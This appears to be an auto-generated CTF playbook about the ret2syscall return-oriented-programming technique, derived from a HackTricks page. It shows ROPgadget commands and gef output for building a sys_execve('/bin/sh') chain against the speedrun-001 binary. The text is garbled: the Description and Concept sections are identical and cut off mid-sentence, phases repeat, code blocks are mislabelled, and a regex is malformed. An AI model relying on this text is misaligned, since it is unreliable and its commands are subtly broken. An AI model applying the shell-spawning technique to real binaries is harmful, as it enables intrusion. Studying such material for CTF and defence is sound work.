# Ret2syscall

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-89407FB1B597D355`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

This is similar to Ret2lib, however, in this case we won't be calling a function from a library. In this case, everything will be prepared to call the syscall sys_execve with some arguments to execute /bin/sh. This technique is usually performed on binaries that are compiled statically, so there might be plenty of gadgets and syscall instructions. In order to prepare the call for the syscall it's needed the following configuration: rax: 59 Specify sys_execve rdi: ptr to "/bin/sh" specify file to execute rsi: 0 specify no arguments passed rdx: 0 specify no environment variables passed So, basically it's needed to write the string /bin/sh somewhere and then perform the syscall (being aware of

## Concept

This is similar to Ret2lib, however, in this case we won't be calling a function from a library. In this case, everything will be prepared to call the syscall sys_execve with some arguments to execute /bin/sh. This technique is usually performed on binaries that are compiled statically, so there might be plenty of gadgets and syscall instructions. In order to prepare the call for the syscall it's needed the following configuration: rax: 59 Specify sys_execve rdi: ptr to "/bin/sh" specify file to execute rsi: 0 specify no arguments passed rdx: 0 specify no environment variables passed So, basically it's needed to write the string /bin/sh somewhere and then perform the syscall (being aware of

## Objective

Reproduce the documented solution for Ret2syscall and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Register gadgets
- Writable memory
- Write String in memory
- Automate ROP chain

## Tools

python, pwntools, gdb, file, git

## Phases

### analysis: Register gadgets

Let's start by finding how to control those registers: With these addresses it's possible to write the content in the stack and load it into the registers.

```bash
ROPgadget --binary speedrun-001 | grep -E "pop (rdi|rsi|rdx\rax) ; ret"
0x0000000000415664 : pop rax ; ret
0x0000000000400686 : pop rdi ; ret
0x00000000004101f3 : pop rsi ; ret
0x00000000004498b5 : pop rdx ; ret
```

### analysis: Writable memory

First you need to find a writable place in the memory

**Expected:** gef> vmmap
[ Legend:  Code | Heap | Stack ]
Start              End                Offset             Perm Path
0x0000000000400000 0x00000000004b6000 0x0000000000000000 r-x /home/kali/git/nightmare/modules/07-bof_static/dcquals19_speedrun1/speedrun-001
0x00000000006b6000 0x00000000006bc000 0x00000000000b6000 rw- /home/kali/git/nightmare/modules/07-bof_static/dcquals19_speedrun1/speedrun-001
0x00000000006bc000 0x00000000006e0000 0x0000000000000000 rw- [heap]

### analysis: Write String in memory

Then you need to find a way to write arbitrary content in this address

```python
ROPgadget --binary speedrun-001 | grep " : mov qword ptr \["
mov qword ptr [rax], rdx ; ret #Write in the rax address the content of rdx
```

### analysis: Automate ROP chain

The following command creates a full sys_execve ROP chain given a static binary when there are write-what-where gadgets and syscall instructions:

```bash
ROPgadget --binary vuln --ropchain
```

### analysis: Register gadgets

Let's start by finding how to control those registers: With these addresses it's possible to write the content in the stack and load it into the registers.

```c
ROPgadget --binary speedrun-001 | grep -E "pop (rdi|rsi|rdx\rax) ; ret"
0x0000000000415664 : pop rax ; ret
0x0000000000400686 : pop rdi ; ret
0x00000000004101f3 : pop rsi ; ret
0x00000000004498b5 : pop rdx ; ret
```

### analysis: Write String in memory

Then you need to find a way to write arbitrary content in this address

```bash
ROPgadget --binary speedrun-001 | grep " : mov qword ptr \["
mov qword ptr [rax], rdx ; ret #Write in the rax address the content of rdx
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/README.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/reversing-and-exploiting/linux-exploiting-basic-esp/stack-overflow/rop-syscall-execv.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
